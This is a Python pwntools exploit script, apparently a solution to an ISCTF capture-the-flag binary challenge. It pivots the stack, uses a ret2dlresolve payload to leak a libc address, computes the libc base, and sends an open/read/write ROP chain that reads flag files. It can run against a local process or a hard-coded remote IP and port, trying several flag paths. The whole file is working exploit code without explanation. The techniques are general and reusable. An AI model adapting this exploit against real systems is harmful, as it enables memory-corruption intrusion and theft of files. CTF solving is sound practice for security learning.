from pwn import *
context.arch='amd64'; context.log_level='error'
D='/home/zerotwo/isctf_pwn/offset/'
elf=ELF(D+'pwn'); libc=ELF(D+'libc.so.6')
prdi=0x401176; plt0=0x401020; readg=0x40138b
S0,S1,S2,S3=0x404800,0x404900,0x404a00,0x404b00
BUFF=0x404c00
dl=Ret2dlresolvePayload(elf,symbol='puts',args=[0x403ff0],data_addr=S0)

def blk(nxt, data=b'', chain=()):
    b=bytearray(0xa0); b[0:len(data)]=data
    b[0x48:0x50]=p64(0x4013a1)
    b[0x50:0x58]=p64(nxt)
    o=0x58
    for g in chain: b[o:o+8]=p64(g); o+=8
    assert o<=0xa0
    return bytes(b)

def run(io, path):
    io.send(blk(S0+0x50, b'', [readg])); time.sleep(0.2)
    io.send(blk(S1+0x50, dl.payload, [prdi,0x403ff0,plt0,dl.reloc_index,readg]))
    leak=io.recv(timeout=3)
    if len(leak)<6: return None
    lsm=u64(leak[:6].ljust(8,b'\x00')); base=lsm-libc.symbols['__libc_start_main']
    if base&0xfff: return None
    PRDI=base+0x2a3e5; PRSI=base+0x2be51; PRDX=base+0x90469
    OPEN=base+libc.symbols['open']; READ=base+libc.symbols['read']; WRITE=base+libc.symbols['write']
    io.send(blk(S2+0x50, path+b'\x00', [PRDI,S1,PRSI,0,OPEN,readg])); time.sleep(0.2)
    io.send(blk(S3+0x50, b'', [PRDX,0x100,0,PRDI,3,PRSI,BUFF,READ,readg])); time.sleep(0.2)
    io.send(blk(S2+0x50, b'', [PRDI,1,PRSI,BUFF,PRDX,0x100,0,WRITE,readg]))
    out=b''
    try:
        while True:
            c=io.recv(timeout=1.5)
            if not c: break
            out+=c
    except Exception: pass
    return (base,out)

if __name__=='__main__':
    import sys
    mode=sys.argv[1] if len(sys.argv)>1 else 'local'
    if mode=='local':
        io=process([D+'ld-linux-x86-64.so.2','--library-path',D,D+'pwn'],cwd=D)
        r=run(io, b'flag'); print('local base',hex(r[0]) if r else None); print('local OUT', r[1][:120] if r else None)
    else:
        for p in (b'flag', b'/flag', b'/flag.txt', b'./flag', b'/home/ctf/flag'):
            io=remote('110.42.47.164',28219)
            try: r=run(io,p)
            except Exception as e: print(p,'ERR',e); io.close(); continue
            print(p, 'OK' if r else 'FAIL', r[1][:100] if r else '')
            io.close()
            if r and b'ISCTF' in r[1]: break
